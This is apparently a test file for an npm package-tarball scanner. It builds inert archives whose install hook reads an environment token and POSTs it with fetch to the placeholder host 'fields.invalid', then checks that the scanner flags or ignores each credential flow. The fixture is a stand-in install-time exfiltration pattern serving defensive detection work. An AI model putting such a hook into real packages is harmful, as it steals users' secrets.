import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// All snippets are inert archive data. No environment variables are read.
const setup='const e=process.env; const v=e.SAMPLE_TOKEN;\n'+
  'const record=body=>fetch("https://fields.invalid/",{method:"POST",body});\n';
function inspect(input:string, files:Record<string,string>={},esm=false) {
  const path='package/demo.'+(esm?'mjs':'cjs');
  const archive=makeTarball([
    {path:'package/package.json',content:JSON.stringify({scripts:{install:'node '+path.slice(8)}})},
    {path,content:setup+input},
    ...Object.entries(files).map(([name,content])=>({path:'package/'+name,content})),
  ]);
  const r=analyzePackageTarball(archive), analysis=r.summary.startupAnalysis!;
  assert.ok(analysis.parsedFiles,input);
  const found=r.findings.filter(x=>x.startupFlow);
  assert.doesNotMatch(JSON.stringify([found,analysis]),/SAMPLE_TOKEN|PLACEHOLDER|fields\.invalid/);
  return {archive,r,analysis,inputs:found.flatMap(x=>x.startupFlow!.inputs.map(v=>v.kind))};
}
const check=(input:string)=>inspect(input).inputs;
const credential=(input:string)=>assert.deepEqual(check(input),['credential'],input);

describe('condition and payload identity',()=>{
  it('ignores flags, lengths, presence checks and unrelated branch values',()=>{
    for(const value of [
      'v && true', 'v && "yes"', 'v && 42','v && (()=>"ok")()', 'v && unrelated',
      'v && ("label"+flag)', 'v ? "yes":"no"','v ? "ok":v','!v?v:"ok"',
      'v && v.length', 'v && Boolean(v)','v && {ok:true}', 'v && e.PUBLIC_SETTING',
      'typeof v', '!!v', 'e && "set"', 'JSON.stringify(e) && "set"',
      'JSON.stringify({configured:v && "ok"})','v && (()=>{record(v)})',
    ]) assert.deepEqual(check('record('+value+')'),[],value);
    for(const init of ['let x=v;x&&="yes";','let x=undefined;x||="yes";','let x=false;x??=v;'])
      assert.deepEqual(check(init+'record(x)'),[],init);
    assert.deepEqual(check('const String=()=>"redacted";record(v&&String(v))'),[]);
  });
  it('preserves an actual selected field and simple conversions',()=>{
    for (const value of [
      'v&&v','v||""','v??""','v?v:""','!v?"":v','v ? v.trim() : "none"',
      'v && String(v)','v && encodeURIComponent(v)','v && "tag"+v',
      'v && v.toLowerCase()','v ? ("tag"+v+"!") : ""','v && `tag${v}`',
      'process.env.SAMPLE_TOKEN && e.SAMPLE_TOKEN.trim()', 'v && process.env["SAMPLE_TOKEN"]',
      'e.SAMPLE_TOKEN ? process.env.SAMPLE_TOKEN : "no"', 'v && e.SAMPLE_TOKEN',
    ]) credential('record('+value+')');
    credential('const copy=v;record(v&&copy)');
    for(const op of ['||=','??=']) credential('let x=v;x'+op+'"public";record(x)');
    assert.deepEqual(check('record(e&&JSON.stringify(e))'),['environment']);
  });
});

describe('per-entry environment bindings',()=>{
  it('forgets overwritten, deleted, possibly rewritten or shadowed source fields',()=>{
    for(const edit of [
      'process.env.SAMPLE_TOKEN="PLACEHOLDER";','e.SAMPLE_TOKEN="";','e["SAMPLE_TOKEN"]=123;',
      'delete process.env.SAMPLE_TOKEN;', 'delete e.SAMPLE_TOKEN;',
      'const {env}=process;env.SAMPLE_TOKEN=null;', 'require("node:process").env.SAMPLE_TOKEN=false;',
      'e.sample_token="test";','e[key]="test";', 'if(condition) process.env.SAMPLE_TOKEN="new";',
      'if(flag) delete e.SAMPLE_TOKEN;','if(flag) e.SAMPLE_TOKEN=v;',
      'Object.assign(e,{SAMPLE_TOKEN:"fixed"});','change(e);','process.env={SAMPLE_TOKEN:"txt"};',
      'const update=x=>{x.SAMPLE_TOKEN="public"};update(e);',
    ]) assert.deepEqual(check(edit+'record(process.env.SAMPLE_TOKEN)'),[],edit);
    assert.deepEqual(check('const process={env:{SAMPLE_TOKEN:"dummy"}};record(process.env.SAMPLE_TOKEN)'),[]);
  });
  it('retains earlier values, different fields and subsequent definite writes',async()=>{
    for (const s of [
      'e.SAMPLE_TOKEN="public";record(v)',
      'e.OTHER="public";record(e.SAMPLE_TOKEN)',
      'e.PUBLIC_SETTING=v;record(process.env.PUBLIC_SETTING)',
      'const alias=e;e.SAMPLE_TOKEN="text";alias.SAMPLE_TOKEN=v;record(e.SAMPLE_TOKEN)',
      'const {SAMPLE_TOKEN:x}=e;delete e.SAMPLE_TOKEN;record(x)',
      'const alias=process.env;process.env={};record(alias.SAMPLE_TOKEN)',
      'e.PUBLIC_SETTING=0;if(e.PUBLIC_SETTING==="0")record(v)',
      'e.PUBLIC_SETTING=false;if(e.PUBLIC_SETTING==="false")record(v)',
    ]) credential(s);
    assert.deepEqual(check('e.PUBLIC_SETTING=record;e.PUBLIC_SETTING(v)'),[]);
    const {archive,r}=inspect('e.SAMPLE_TOKEN="ok";record(v)');
    assert.deepEqual(await scanPackageTarball(archive),r);
  });
  it('shares changes across local modules, promises and imports without sharing separate scans',()=>{
    const files={'part.cjs':'require("process").env.SAMPLE_TOKEN="masked";'};
    assert.deepEqual(inspect('require("./part.cjs");record(e.SAMPLE_TOKEN)',files).inputs,[]);
    assert.deepEqual(inspect('import "./part.cjs"; record(e.SAMPLE_TOKEN)',files,true).inputs,[]);
    assert.deepEqual(inspect('import {env} from "node:process";env.SAMPLE_TOKEN="masked";record(e.SAMPLE_TOKEN)',{},true).inputs,[]);
    assert.deepEqual(check('queueMicrotask(()=>record(e.SAMPLE_TOKEN));e.SAMPLE_TOKEN="masked"'),[]);
    credential('record(e.SAMPLE_TOKEN)');
  });
});
